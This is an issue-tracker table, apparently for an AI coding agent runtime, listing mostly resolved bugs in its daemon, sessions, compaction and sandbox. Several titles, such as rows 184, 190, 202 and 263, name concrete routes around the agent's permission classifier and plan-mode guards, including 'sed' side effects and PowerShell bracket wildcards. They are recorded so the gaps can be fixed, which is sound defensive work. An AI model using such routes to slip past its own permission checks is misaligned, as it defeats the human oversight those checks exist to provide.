| 303 | High | Resolved | Bundled Windows binary resolved srt-win.exe onto Bun's virtual `B:\` drive, so the sandbox backend was permanently unavailable | bundled (Bun `--compile`) Windows builds | v0.7.96-alpha.1 | 2026-08-24 | 2026-08-24 |
| 302 | High | Resolved | Runtime completion fallback could publish an empty A2A answer before the coding result settled | v0.7.79 Runtime completion fallback | v0.7.95 release | 2026-08-23 | 2026-08-23 |
| 301 | High | Resolved | Stale invalid learning lock could stall interactive work and TUI teardown lacked a direct terminal restore fallback | shared learning lock / fullscreen TUI | v0.7.95 release | 2026-08-23 | 2026-08-23 |
| 300 | Medium | Resolved | Sandboxed git `safe.directory` trust set misaligned with authorized roots | v0.7.93 ASRT 0.0.65 git trust | v0.7.94 | 2026-08-20 | 2026-08-21 |
| 299 | High | Resolved | Previous-boot foreign Windows ACL markers blocked SDK-owned Runtime exit settlement | v0.7.91 Runtime exit settlement | v0.7.93 | 2026-08-19 | 2026-08-19 |
| 298 | High | Resolved | Provider SDK abort wrapper bypasses managed Stop classification and becomes a credential failure | v0.7.69 managed run-scoped credentials | v0.7.93 | 2026-08-19 | 2026-08-19 |
| 297 | Medium | Resolved | Durable Windows cleanup failure still consumed the full orderly daemon-exit window before exact recovery | v0.7.91 Runtime exit settlement | v0.7.93 | 2026-08-19 | 2026-08-19 |
| 296 | High | Resolved | Sparse `uiHistory` projection suppresses canonical conversation after `-r` resume | v0.7.51 UI history replay | v0.7.92 development | 2026-08-18 | 2026-08-18 |
| 295 | High | Resolved | Complete Runtime exit could strand a same-boot Windows ACL owner and could not resume safely after host relaunch | v0.7.79 managed Runtime shutdown | v0.7.91 release | 2026-08-17 | 2026-08-17 |
| 293 | High | Resolved | Managed compaction context replacement makes ordinary history ambiguous and duplicates paged conversations | v0.7.80 managed-run-context stripping | v0.7.89 release | 2026-08-16 | 2026-08-16 |
| 292 | High | Resolved | Actor settlement deadline conflates storage eligibility, canonical commit, and post-commit maintenance | v0.7.85 Actor settlement convergence | v0.7.88 release | 2026-08-15 | 2026-08-15 |
| 291 | High | Resolved | Crashed inline Runtime owner leaves daemon startup permanently fenced | v0.7.69 owner-policy fencing | v0.7.86 release | 2026-08-11 | 2026-08-11 |
| 290 | Medium | Resolved | Mixed-case custom provider aliases lose model autocomplete | custom provider model completion | v0.7.85 release | 2026-08-10 | 2026-08-10 |
| 289 | High | Resolved | Windows workspace sandbox recursively stamped broad home and temp ACLs in the shell timeout | v0.7.85 Agent Home shell hardening | v0.7.85 release | 2026-08-10 | 2026-08-10 |
| 288 | Medium | Resolved | Repo-intelligence warm Worker retained its peak memory after cache construction | v0.7.41 startup prewarm | v0.7.85 release | 2026-08-10 | 2026-08-10 |
| 287 | High | Resolved | Terminal Run recovery replayed complete event histories and blocked CLI startup | v0.7.79 Runtime lifecycle recovery | v0.7.85 release | 2026-08-10 | 2026-08-10 |
| 286 | High | Resolved | Learned Skill fallback scope was searched in the wrong physical project root | v0.7.85 development multi-scope repair | v0.7.85 release | 2026-08-09 | 2026-08-09 |
| 285 | High | Resolved | Auto mode left agent-home roots and Runtime control paths mutable | v0.7.74 deterministic read fast paths | v0.7.85 release | 2026-08-09 | 2026-08-09 |
| 284 | High | Resolved | Managed-task compaction no-ops can permanently trip the summary circuit breaker | v0.7.80 managed-run-context stripping | v0.7.85 release | 2026-08-07 | 2026-08-08 |
| 283 | Medium | Resolved | REPL hides the canonical sidecar item and appends duplicated verifier evidence after Worker retry | v0.7.43 first-class sidecar messages | v0.7.84 development | 2026-08-07 | 2026-08-07 |
| 282 | High | Resolved | Agent progress persistence backlog can self-fence its live owner and make an unknown Run reject Stop | v0.7.79 bounded Actor settlement | v0.7.85 release | 2026-08-06 | 2026-08-11 |
| 281 | High | Resolved | Runtime input submission reads mutable canonical Session before resolving its authoritative Run target | v0.7.69 Runtime input submission | v0.7.82 release | 2026-08-05 | 2026-08-05 |
| 280 | High | Resolved | Daemon managed Run Stop does not fence cooperative work or preserve Abort causality through credential redaction | v0.7.69 daemon managed Runs | v0.7.82 release | 2026-08-05 | 2026-08-05 |
| 279 | Medium | Resolved | Daemon Host Tool merge drops MCP capability snapshots and leaks host tools into server-filtered search | v0.7.70 progressive MCP discovery | v0.7.82 release | 2026-08-05 | 2026-08-05 |
| 278 | High | Resolved | Managed Runtime publishes completed turns without a durable canonical Session boundary | v0.7.79 Runtime Session persistence | v0.7.80 release | 2026-08-04 | 2026-08-04 |
| 277 | High | Resolved | Synchronous tokenization precedes tool-output byte/line spill | v0.7.74 tool attention admission | v0.7.80 release | 2026-08-04 | 2026-08-04 |
| 276 | High | Resolved | Release preparation reused a stale F274 experiment, narrowed sibling provenance to control scope, and silently dropped a daemon host binding | v0.7.80 release preparation | v0.7.80 release | 2026-08-04 | 2026-08-04 |
| 275 | High | Resolved | Auto permission analysis treated ordinary search scopes and tool metadata as unresolved and retried truncated classifiers unchanged | v0.7.79 development | v0.7.80 release | 2026-08-04 | 2026-08-04 |
| 274 | Medium | Resolved | Unchanged A2A revisions emit false hot-reload notices and trigger unnecessary TUI redraws | v0.7.69 integration hot reload | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 273 | Medium | Resolved | Runtime actor subprocess test inherited Node environment-proxy warnings | v0.7.79 Runtime actor owner liveness test | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 272 | Medium | Resolved | Qwen review found false-success MCP close, private package imports, and daemon outcome accumulation | v0.7.79 development | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 271 | Medium | Resolved | GLM review found an unbounded boundary projection and small lifecycle/parser hardening gaps | v0.7.79 development | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 270 | High | Resolved | Always-on classifier low effort could produce an impossible output/thinking budget | v0.7.73 side-query effort fallback; exposed by v0.7.79 Qwen 3.8 default | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 269 | High | Open | POSIX daemon hard-stop lacks a retained kernel process handle | v0.7.79 daemon stop watchdog | - | 2026-08-03 | - |
| 268 | High | Resolved | Auto[LLM] retained category-based approvals and a pre-classifier Tier 0 gate | v0.7.33; retained through v0.7.79 development | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 267 | High | Resolved | Daemon serve host could outlive a successful Runtime stop | v0.7.66 process-hosted daemon | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 266 | High | Resolved | Auto-mode fault logs exposed exception secrets and allow hazard typing widened | v0.7.79 classifier decision fix | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 265 | High | Resolved | Classifier auxiliary fields could override a valid Auto[LLM] decision | v0.7.79 classifier output hardening | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 264 | Medium | Resolved | Empty persisted conversations were reported as missing lineage | v0.7.79 conversation projection | v0.7.79 development | 2026-08-03 | 2026-08-03 |
| 263 | High | Resolved | Auto permission fast paths and Coding intent propagation could bypass complete review | v0.7.79 development | v0.7.79 development | 2026-08-02 | 2026-08-02 |
| 262 | High | Resolved | Session lifecycle operations can orphan recoverable conversation cache content | v0.7.79 development | v0.7.79 development | 2026-08-02 | 2026-08-02 |
| 261 | Medium | Resolved | Prepared Session append rereads the complete conversation bundle | v0.7.79 development | v0.7.79 development | 2026-08-02 | 2026-08-02 |
| 260 | High | Resolved | Shell read-only inspection, intent binding, and classifier protocol drift caused spurious Auto approvals | v0.7.33; amplified by v0.7.79 development | v0.7.79 development | 2026-08-02 | 2026-08-02 |
| 259 | Medium | Resolved | REPL startup persists zero-message sessions before the first prompt | v0.7.72 Runtime REPL bridge | v0.7.79 development | 2026-08-02 | 2026-08-02 |
| 258 | Medium | Resolved | TodoList content and labels can ignore the query and UI locale | v0.7.79 development | v0.7.79 development | 2026-08-01 | 2026-08-01 |
| 257 | High | Resolved | Legacy compaction copies cannot be safely folded by hosts | legacy compaction/resume persistence | v0.7.79 development | 2026-08-01 | 2026-08-01 |
| 256 | High | Open | Windows child containment cannot prove descendant closure after an intermediate parent exits | Windows LLM, MCP, daemon-startup, and Worker-owned child processes | v0.7.92 stale coordinator-ticket/recorded-release slice; descendant closure follow-up unassigned | 2026-08-01 | - |
| 255 | High | Resolved | Runtime teardown and cancellation could report completion across indeterminate lifecycle boundaries | Runtime SDK lifecycle and daemon protocol | v0.7.79 development | 2026-08-01 | 2026-08-01 |
| 254 | High | Resolved | First v0.7.78 Session reconciliation replays historical messages as new lineage entries | v0.7.78 lineage reconciliation | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 253 | Medium | Resolved | Parallel quality-strategy admissions conflict on unrelated Actor progress | v0.7.77 quality-strategy admission | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 252 | High | Resolved | Cancelled shell environment probes can return before descendants terminate | configured-shell environment probing | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 251 | High | Resolved | Published Runtime Worker resolves a handler sidecar that is not shipped | v0.7.66 Worker-hosted Runtime | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 250 | Medium | Resolved | Windows programmable commands use non-portable module paths and hide load failures | programmable command support | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 249 | High | Resolved | Standalone executable re-enters KodaX when launching JavaScript children | Bun standalone child integrations | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 248 | High | Resolved | REPL Session IDs collide for contexts created in the same second | legacy REPL Session ID generator | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 247 | High | Resolved | Runtime cold Session snapshots repeat storage reads, locator scans, and materialization | v0.7.79 development | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 246 | High | Resolved | Runtime coalescing release closure could reuse legacy daemons, exceed 8KiB, and mis-test cancellation | v0.7.79 development | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 245 | High | Resolved | Windows sandbox runner cannot launch from a user-level global npm install | v0.7.78 Windows ASRT integration | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 244 | High | Resolved | Runtime streaming deltas create an event, sequence-allocation, and persistence storm | v0.7.64 Runtime event contract | v0.7.79 development | 2026-07-31 | 2026-07-31 |
| 243 | High | Resolved | Runtime Worker omits configured A2A Agents from dispatchable catalog and execution | v0.7.66 Worker-hosted Runtime | v0.7.79 development | 2026-07-30 | 2026-07-30 |
| 242 | Medium | Resolved | First launch opens metadata setup when no provider credential exists | v0.7.73 first-run provider setup | v0.7.79 development | 2026-07-30 | 2026-07-30 |
| 241 | High | Resolved | Standalone Bun binary executes every CLI command twice | v0.7.72 lightweight resume bootstrap | v0.7.79 development | 2026-07-30 | 2026-07-31 |
| 240 | High | Resolved | Runtime lifecycle can remain active after executor settlement and history reads can hang or mutate legacy Sessions | Runtime SDK lifecycle and transcript observation | v0.7.79 development | 2026-07-30 | 2026-07-30 |
| 239 | High | Resolved | Session archive can pair a moved main file with an orphan destination sidecar | sidecar-aware Session archive/unarchive | v0.7.79 development | 2026-07-30 | 2026-07-30 |
| 238 | High | Resolved | Durable island recovery can violate transcript append order and compaction clone provenance | v0.7.74 durable compacted-history recovery | v0.7.79 development | 2026-07-30 | 2026-07-30 |
| 237 | High | Resolved | Production learning reviewer omitted the learned Skill slug constraint | v0.7.78 development | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 236 | High | Resolved | Production learning reviewer under-specified its unified output shape | v0.7.78 development | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 235 | High | Resolved | v0.7.78 semantic release gates had no frozen current-policy runners | v0.7.78 release candidate | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 234 | Medium | Resolved | Standalone sandbox environment gate assumed Windows argv transport on POSIX | v0.7.78 standalone sandbox broker tests | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 233 | High | Resolved | Learned Skill canary could trust before all outcomes settled and record a stale artifact identity | v0.7.78 development | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 232 | Medium | Resolved | Workspace shell sandbox did not deny reads from sensitive home credential paths | v0.7.78 ASRT workspace shell sandbox | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 231 | Medium | Resolved | Explicit memory intent was discarded when the root episode was cancelled | v0.7.78 governed memory intent lifecycle | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 230 | Medium | Resolved | PID-only Actor owner liveness could pin crashed Runtime ownership after PID reuse | v0.7.78 development | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 229 | Medium | Resolved | A2A ephemeral listener could publish a Fetch-blocked loopback endpoint | v0.7.69 built-in A2A listener | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 228 | High | Resolved | Runtime Auto v4 capability still accepted and advertised v3 persistent-fallback semantics | v0.7.78 development | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 227 | High | Resolved | Root memory loop did not reliably capture explicit user remember intent in AMA and queued turns | v0.7.68 MemorySession; AMA lifecycle gap | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 226 | Medium | Resolved | Runtime client broker prompted for already-allowed Edit calls and Plan blocked Skill loading | v0.7.66 Runtime broker / Skill tool metadata | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 225 | Medium | Resolved | Release gates encoded stale semantics or ignored background lifecycle | legacy regression assertions and cleanup | v0.7.78 development | 2026-07-29 | 2026-07-29 |
| 224 | High | Resolved | Concurrent Runtime owners could recover live Actor turns and make interrupt, list, and wait diverge | v0.7.72 Runtime Actor persistence | v0.7.78 development | 2026-07-28 | 2026-07-28 |
| 223 | High | Resolved | Auto[LLM] timeouts and exact workspace mutations caused spurious or hard permission stops | v0.7.33 | v0.7.78 development | 2026-07-28 | 2026-07-28 |
| 222 | High | Resolved | Invalid optional integration config aborts daemon cold start and discards child diagnostics | v0.7.69 integration hot reload | v0.7.77 development | 2026-07-28 | 2026-07-28 |
| 221 | High | Resolved | FEATURE_276 review found initialization bypass, help side effects, invalid-config, and concurrent overwrite gaps | v0.7.78 development | v0.7.78 development | 2026-07-28 | 2026-07-28 |
| 220 | Low | Resolved | Integration hot-reload output overwrites the Ink status bar | v0.7.69 integration hot reload | v0.7.77 development | 2026-07-28 | 2026-07-28 |
| 219 | Medium | Resolved | Daemon start can report healthy while its returned state is still starting | runtime daemon child startup | v0.7.77 development | 2026-07-27 | 2026-07-27 |
| 218 | High | Resolved | Missing historical image files make every later Provider run fail | image-path history introduction | v0.7.77 development | 2026-07-27 | 2026-07-27 |
| 217 | High | Resolved | CLI bridge confuses ACP IDs with native CLI resume IDs and shares a default session | CLI bridge introduction | v0.7.77 development | 2026-07-27 | 2026-07-27 |
| 216 | High | Resolved | Codex CLI and Gemini CLI cache usage is dropped by the CLI event bridge | CLI bridge introduction | v0.7.77 development | 2026-07-27 | 2026-07-27 |
| 215 | High | Resolved | Managed Provider requests omit stable prompt-cache session affinity | v0.7.77 development and earlier | v0.7.77 development | 2026-07-27 | 2026-07-27 |
| 214 | High | Resolved | Daemon shell tools freeze startup PATH and expose inherited credentials | v0.7.77 and earlier | v0.7.77 development | 2026-07-26 | 2026-07-27 |
| 213 | High | Resolved | Published v0.7.77 archive predates AMA request-only managed-context reinjection | v0.7.77 package | v0.7.77 repack | 2026-07-26 | 2026-07-26 |
| 212 | High | Resolved | v0.7.77 review found child-briefing corruption, lossy interrupt validation, and terminal/schema contract drift | v0.7.77 development | v0.7.77 development | 2026-07-26 | 2026-07-26 |
| 211 | High | Resolved | AMA stable System prompt still embeds the Session scratch path across new Sessions | v0.7.77 development | v0.7.77 development | 2026-07-26 | 2026-07-26 |
| 210 | High | Resolved | Runtime diagnostic identity and latest cache query contracts are incomplete | v0.7.77 development | v0.7.77 development | 2026-07-26 | 2026-07-26 |
| 209 | High | Resolved | Child cache/context review found diagnostic identity, wire hashing, Workflow leaf, and specialist compatibility gaps | v0.7.77 development | v0.7.77 development | 2026-07-26 | 2026-07-26 |
| 208 | Medium | Resolved | v0.7.77 review found unbounded active-Run continuation and narrow memory prompt-safety matching | v0.7.77 release candidate | v0.7.77 release candidate | 2026-07-26 | 2026-07-26 |
| 207 | Medium | Resolved | Provider-only model selection leaves Runtime Auto LLM without the provider default model | v0.7.73 Runtime Auto preflight | v0.7.77 release candidate | 2026-07-25 | 2026-07-25 |
| 206 | Medium | Resolved | Static provider model catalogs duplicated default models in REPL completion and SDK listings | v0.7.43 static model catalog; expanded v0.7.76 | v0.7.77 release candidate | 2026-07-25 | 2026-07-25 |
| 204 | Medium | Resolved | Auto mode could render without an engine and rapid permission-mode writes could settle out of order | v0.7.72 Runtime REPL bridge | v0.7.74 | 2026-07-23 | 2026-07-23 |
| 203 | High | Resolved | Compaction recovery guidance detached the compaction entry from the active lineage | v0.7.74 development | v0.7.74 | 2026-07-23 | 2026-07-23 |
| 202 | High | Resolved | PowerShell bracket wildcards could bypass protected-path auto-mode review | v0.7.74 development | v0.7.74 | 2026-07-23 | 2026-07-23 |
| 201 | Medium | Resolved | Model wait treated Runtime system reminders as mailbox activity and Workflow guidance still implied progress waiting | v0.7.74 development | v0.7.74 | 2026-07-23 | 2026-07-23 |
| 200 | High | Resolved | Restored unacknowledged Agent completions did not repopulate the model mailbox | v0.7.74 development | v0.7.74 | 2026-07-23 | 2026-07-23 |
| 199 | High | Resolved | Runtime accepts interrupt input after the final safe boundary and terminalizes it without delivery | v0.7.74 development | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 198 | High | Resolved | Compaction could evict exact history before durable persistence and offered no model-facing recovery | v0.7.46; exposed by v0.7.74 review | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 197 | Medium | Resolved | User-shaped compaction checkpoints caused round-exit query and final duplication | v0.7.74 development | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 196 | High | Resolved | Physical-only tool-result admission let pathological grep output dominate large contexts | v0.7.69 | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 195 | High | Resolved | Auto-mode sent safe static reads to the LLM while sensitive reads bypassed deterministic review | v0.7.33; exposed by v0.7.74 review | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 194 | High | Resolved | Agent coordination could reject local specialists, amplify progress polling, duplicate terminal output, and corrupt resumed tool history | v0.7.72-v0.7.74 | v0.7.74 | 2026-07-22 | 2026-07-22 |
| 193 | Medium | Resolved | Runtime daemon rejects interrupt input instead of injecting it into the active Run | v0.7.69 | v0.7.73 development | 2026-07-21 | 2026-07-21 |
| 192 | High | Resolved | Large compaction used the model window for protection, covered only one rolling chunk, and exposed ambiguous/unbounded SDK state | v0.7.73 and earlier | v0.7.74 | 2026-07-21 | 2026-07-21 |
| 191 | High | Resolved | Auto permission review lacked a complete, compact mutation model | v0.7.33 | v0.7.73 | 2026-07-21 | 2026-07-21 |
| 190 | High | Resolved | Legacy matcherless grants and escaped JSON credentials bypassed new safety boundaries | v0.7.72 and earlier; expanded v0.7.73 RC | v0.7.73 | 2026-07-20 | 2026-07-20 |
| 189 | High | Resolved | Auto sidecar effort, Runtime session settings, and reasoning command state could diverge | v0.7.33; expanded v0.7.73 | v0.7.73 | 2026-07-20 | 2026-07-20 |
| 188 | High | Resolved | Auto classifier projection, transcript boundaries, and first-run environment ordering were incomplete | v0.7.33; expanded v0.7.72 RC | v0.7.73 | 2026-07-20 | 2026-07-20 |
| 187 | High | Resolved | Shared-daemon Auto permission ownership, upgrade fencing, preview bounds, and SDK compatibility were incomplete | v0.7.72 RC | v0.7.72 | 2026-07-19 | 2026-07-19 |
| 186 | High | Resolved | Daemon event subscriptions had no readiness boundary and could miss the first cross-client event | v0.7.66 | v0.7.72 | 2026-07-19 | 2026-07-19 |
| 185 | Medium | Resolved | Learning lock crash recovery can time out before stale ownership is reclaimable (governed learning lock retired in FEATURE_309) | v0.7.68; expanded v0.7.72 RC | `v0.8.0-alpha.1` (`FEATURE_309`) | 2026-07-19 | 2026-12-16 |
| 184 | High | Resolved | `sed` side effects can bypass plan-mode write classification (`sed`/`awk` removed from read-only whitelist; pinned in `permission.test.ts`) | v0.5.36 | `v0.7.97` | 2026-07-19 | 2026-12-16 |
| 183 | High | Resolved | CLI daemon startup failures and forced test exits could leave detached Node processes | v0.7.66-v0.7.72-hotfix.0 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 182 | Medium | Resolved | Windows lifecycle lock contention surfaced as fatal `EPERM` during concurrent memory forgets | v0.7.68 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 181 | Medium | Resolved | MiniMax M3 default upgrade left the media capability regression stale | v0.7.72-dev | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 180 | High | Resolved | Queued user input used a different root scope and could not wake `wait_agent` | v0.7.72-dev | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 179 | High | Resolved | Auto[LLM] eight-second timeout and readonly projections caused spurious approvals | v0.7.33 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 178 | Medium | Resolved | Bare `-r` cancellation retained terminal input until another keypress | v0.7.72-hotfix.0 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 177 | Medium | Resolved | Worker announced and attempted an oversized fresh spawn wave before Actor capacity rejection | v0.7.72-dev | v0.7.72 | 2026-07-18 | 2026-07-18 |
| 176 | High | Resolved | Learning subscription could lose a wake, retain a waiter after disconnect, and cache transient principals without bound | v0.7.72-dev | v0.7.72 | 2026-07-18 | 2026-07-18 |
| 175 | High | Resolved | Actor start/interrupt race could launch with a fresh cancellation handle; closed Actors still accepted mailbox traffic | v0.7.72-dev | v0.7.72 | 2026-07-18 | 2026-07-18 |
| 174 | Medium | Resolved | Bare `-r` session picker exited as cancelled before accepting input | v0.7.69 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 173 | Medium | Resolved | REPL batch history commit collapsed distinct reply times into one timestamp | v0.7.45 | v0.7.72-hotfix.0 | 2026-07-18 | 2026-07-18 |
| 172 | High | Resolved | Daemon Runtime bypassed auto-mode guardrails and treated quoted source text as protected paths | v0.7.64-v0.7.72-hotfix.0 | v0.7.72-hotfix.0 | 2026-07-17 | 2026-07-18 |
| 171 | High | Resolved | Verified Ark Coding image inputs were rejected before provider dispatch | v0.7.57 | v0.7.72-hotfix.0 | 2026-07-17 | 2026-07-17 |
| 170 | High | Resolved | A2A realm-key upgrade hid durable tasks and global admission serialized slow preparation | v0.7.71 | v0.7.71 | 2026-07-17 | 2026-07-17 |
| 169 | High | Resolved | Executor shutdown and daemon auto-start could wait indefinitely or leak startup children | v0.7.67-v0.7.71 | v0.7.71 | 2026-07-17 | 2026-07-17 |
| 168 | High | Resolved | A2A post-closure review found executor shutdown, daemon ownership, and server admission gaps | v0.7.69 | v0.7.71 | 2026-07-16 | 2026-07-16 |
| 167 | High | Resolved | A2A OAuth and hot-activation closure could leak credentials or mutate stale registrations | v0.7.69 | v0.7.71 | 2026-07-16 | 2026-07-16 |
| 166 | High | Resolved | Electron daemon bootstrap mode leaks into user child processes | v0.7.71 RC | v0.7.71 | 2026-07-16 | 2026-07-16 |
| 165 | High | Resolved | Packaged Electron auto-start relaunches the app instead of executing the daemon CLI | v0.7.70 | v0.7.71 | 2026-07-16 | 2026-07-16 |
| 164 | High | Resolved | MCP cross-language zero matches can force an avoidable second model/tool round | v0.7.70 RC | v0.7.70 | 2026-07-15 | 2026-07-15 |
| 163 | High | Resolved | A2A review found endpoint trust, task lifecycle, artifact, and protocol gaps | v0.7.69 | v0.7.70 | 2026-07-15 | 2026-07-15 |
| 162 | High | Resolved | A2A serve drops Runtime defaults and Markdown Agent provider | v0.7.69 | v0.7.70 | 2026-07-15 | 2026-07-15 |
| 161 | High | Resolved | MCP complete discovery can exceed result capacity or trust malformed pagination/cache state | v0.7.70 RC | v0.7.70 | 2026-07-15 | 2026-07-15 |
| 160 | High | Resolved | Shared-daemon rollback omits reverse-bridge mutations and daemon-owned background work | v0.7.70 RC | v0.7.70 | 2026-07-15 | 2026-07-15 |
| 159 | High | Resolved | Windows process cleanup can lose descendants when `taskkill /t` fails under load | v0.7.67 | v0.7.69 | 2026-07-15 | 2026-07-15 |
| 158 | High | Resolved | Post-hoc output/history loss hides evidence and can increase end-to-end token use | v0.7.61 | v0.7.69 | 2026-07-14 | 2026-07-15 |
| 157 | High | Resolved | F267/F269 review found durability, network, concurrency, and diagnostic gaps | v0.7.69 RC | v0.7.69 | 2026-07-14 | 2026-07-14 |
| 156 | Medium | Resolved | Bare `kodax -r` repeatedly full-reads large session sets before opening the picker | v0.7.68 | v0.7.69 | 2026-07-14 | 2026-07-14 |
| 155 | High | Resolved | Bare `kodax -r` exits after selection during the picker-to-TUI handoff | v0.7.68 | v0.7.69 | 2026-07-14 | 2026-07-14 |
| 154 | High | Resolved | FEATURE_267/268 review found remote execution and hot-reload reliability gaps | v0.7.69 RC | v0.7.69 | 2026-07-13 | 2026-07-13 |
| 153 | High | Resolved | FEATURE_260 post-release review found memory guard bypass and persistence isolation gaps | v0.7.68 | v0.7.69 | 2026-07-12 | 2026-07-12 |
| 152 | High | Resolved | FEATURE_260 review found credential, mutation-guard, concurrent persistence, and eval-integrity gaps | v0.7.68 RC | v0.7.68 | 2026-07-12 | 2026-07-12 |
| 151 | High | Resolved | Runtime config tests leak detached daemon processes and interrupted background fixtures can survive | v0.7.67 RC | v0.7.67 | 2026-07-11 | 2026-07-11 |
| 150 | High | Resolved | v0.7.67 外部 Agent 脚本路由与执行平面关闭契约存在发布阻断缺口 | v0.7.67 RC | v0.7.67 | 2026-07-11 | 2026-07-11 |
| 149 | High | Resolved | ACP tests persist empty sessions into the real user store | v0.7.66 | v0.7.67 | 2026-07-11 | 2026-07-11 |
| 148 | High | Resolved | FEATURE_258 外部任务在持久化失败、配置热更新和并发回调下可能失联或状态回退 | v0.7.67 RC | v0.7.67 | 2026-07-10 | 2026-07-10 |
| 147 | High | Resolved | GitHub Release 二进制归档遗漏 Runtime 与工具 Worker sidecar | v0.7.66 RC | v0.7.66 | 2026-07-10 | 2026-07-10 |

| 146 | Medium | Resolved | 图片路径粘贴处理失败时吞掉原始输入且无可见反馈 | v0.7.40 | v0.7.66 | 2026-07-10 | 2026-07-10 |
| 145 | High | Resolved | Runtime daemon / SDK 边界存在生命周期、事件、权限与协议一致性缺口 | v0.7.64-v0.7.66 | v0.7.66 | 2026-07-10 | 2026-07-10 |
| 141 | Medium | Resolved | CI workflow long-red on Linux: cross-platform test bugs (storage list() runtime-inspection, bash background-process, h2 spawn env, skill-creator API-key-at-load) | long-standing (pre-v0.7.49) | `v0.7.97` | 2026-06-18 | 2026-12-16 |
| 136 | Low | Open | 流式 / 滚动时 spinner 动画卡顿 + 计时变慢 — 根因在 CPU 侧每帧渲染（React reconciliation + outputToScreen 全量重建），**非**终端写入字节量（cell-diff + DECSTBM 两次否证 I/O 假设） | 待调研 | - | 2026-05-31 | - |
| 133 | Low | Won't Fix | `repo-intelligence/runtime.test.ts` "falls back to OSS when premium returns malformed preturn payloads" intermittent flake under heavy parallel load — the test and the premium cache it named no longer exist | 待调研 | - | 2026-05-16 | 2026-11-23 |
| 126 | Low | Open | tmux 默认不透传 OSC 8 超链接 — kodax 输出中的 file:// / docs URL 在 tmux 内不可点击 | 一直存在 | - | 2026-04-28 | - |
| 125 | Low | Open | Thinking-mode cross-provider replay — 三个不可测 OpenAI-compat 与 anthropic 官方 strict mode 待实证 | v0.7.28 | - | 2026-04-26 | - |
| 124 | High | Resolved | AMA 子 Agent dispatch 实际触发率偏低 — Controller fanout gate + H1 工具白名单串联收得过紧 (retired by FEATURE_270 / ADR-084) | v0.7.18 | `v0.7.72` / `v0.7.97` | 2026-04-26 | 2026-12-16 |
| 122 | Medium | Open | edit / multi_edit 错误消息在 v0.7.26 过度精简 — 丢失关键信息载体导致 LLM 恢复失败 | v0.7.26 | - | 2026-04-23 | - |


| 120 | High | Resolved | Skill / Plan-mode 调用路径下流式注入 prompt 失效 — `canQueueFollowUps` 未开启 (fixed via Host-backed `hostActiveRunId` queue) | 一直存在 | `v0.8.0-alpha.1` | 2026-04-20 | 2026-12-16 |
| 119 | High | Resolved | Scout 升级 H0→H1 后残留 pre-Scout mutationSurface — Generator 被错误锁为 docs-only (fixed in `role-prompt.ts` & retired by FEATURE_193/ADR-043) | v0.7.20 | `v0.7.43` | 2026-04-19 | 2026-12-16 |
| 118 | Medium | Resolved | esbuild 打包替代 tsc 直接运行 — 消除运行时模块开销与 React dev 模式 (`build-bundle.mjs` + `production-env.cjs`) | v0.7.19 | `v0.7.37` | 2026-04-17 | 2026-12-16 |

| 112 | High | Resolved | ask_user_question 交互机制不完备 — 数字编号歧义 + 缺少 input/multiSelect 模式 | v0.7.18 | v0.7.62 | 2026-04-12 | 2026-07-06 |
| 110 | Low | Resolved | 缺少 /mcp status 和 /mcp refresh REPL 命令 (`builtins.ts` & `integrations-commands.ts`) | v0.7.16 | `v0.7.97` | 2026-04-11 | 2026-12-16 |
| 107 | Medium | Open | harnessProfile 类型命名残留 - H0/H1/H2 应替换为 worker-chain composition | v0.7.16 | - | 2026-04-11 | - |
| 106 | High | Open | Managed-task structured worker blocks remain text-coupled and can fail closed on protocol drift | v0.7.14 | - | 2026-04-08 | - |
| 105 | Medium | Resolved | kodax -c 可选择空 ACP 占位 session，classic REPL 还会忽略 resume | v0.7.14 | v0.7.74 | 2026-04-03 | 2026-07-23 |
| 099 | Low | Resolved | 测试辅助代码重复，局部验证资产需要收敛 (v0.6.13 umbrella refactor debt closed) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
| 098 | Low | Resolved | 重复 helper、兼容层导出、魔法数字与硬编码字符串需要收敛 (v0.6.13 umbrella refactor debt closed; S4 cleanup landed) | v0.6.13 | `v0.8.0-alpha.1` | 2026-03-22 | 2026-12-16 |
